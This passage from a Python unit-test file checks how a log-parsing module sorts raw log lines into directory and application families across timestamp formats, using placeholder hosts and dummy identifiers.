        self.assertEqual(fam.name, "directory")
        self.assertEqual((got["operation"], got["object_class"], got["account"], got["dn"], got["sid"]),
                         ("object record", "user", "alice@example.org", "Alice Smith",
                          "11111111-2222-3333-4444-555555555555"))
        # Non-family guards: free-text 5424 without level and 11-column pipe metrics stay unrecognised
        self.assertIsNone(families.read({"_raw": 'Dec 14 17:24:09 192.0.2.1 1 2026-12-14T17:24:09Z host.example.org svc 1234567 - [meta id="11111111-2222-3333-4444-555555555555"] Item worker : job created in 1234 ms'})[0])
        self.assertIsNone(families.read({"_raw": "1797269438|svc-node-01|queue-name|read|ok|1|1|1|12345|0|0"})[0])

    def test_timestamp_variants_and_host_before_timestamp_app(self):
        cases = (
            ("2026-12-14 19:05:11:456 [12345] DEBUG com.example.auth.HeaderFilter - checking path /tenant/api",
             "DEBUG", "12345", "com.example.auth.HeaderFilter"),
            ("2026-12-14 19:05:11.456+01 [12345] INFO  com.example.auth.HeaderFilter - Auth Header present : yes",
             "INFO", "12345", "com.example.auth.HeaderFilter"),
            ("2026-12-14 19:05:11.456GMT+01:00 [12345] INFO  com.example.auth.HeaderFilter - Auth success",
             "INFO", "12345", "com.example.auth.HeaderFilter"),
            ("2026-12-14 19:05:11.456MEZ [12345] DEBUG com.example.auth.HeaderFilter - checking /tenant",
             "DEBUG", "12345", "com.example.auth.HeaderFilter"),
            ("app-node-01 2026-12-14T19:05:11.456+01 [12345] DEBUG com.example.auth.HeaderFilter - checking /tenant",
             "DEBUG", "12345", "com.example.auth.HeaderFilter"),
        )
        for raw, level, thread, comp in cases:
            with self.subTest(raw=raw):
                fam, got = families.read({"_raw": raw})
                self.assertIsNotNone(fam, raw)
                self.assertEqual((fam.name, got["level"], got["thread"], got["component"]),
                                 ("app", level, thread, comp))
        # Prose guard: host + timestamp + prose error word without structural cue stays unrecognised
        self.assertIsNone(families.read({"_raw": "app-node-01 2026-12-14 19:05:11 error opening file"})[0])


if __name__ == "__main__":
    unittest.main()
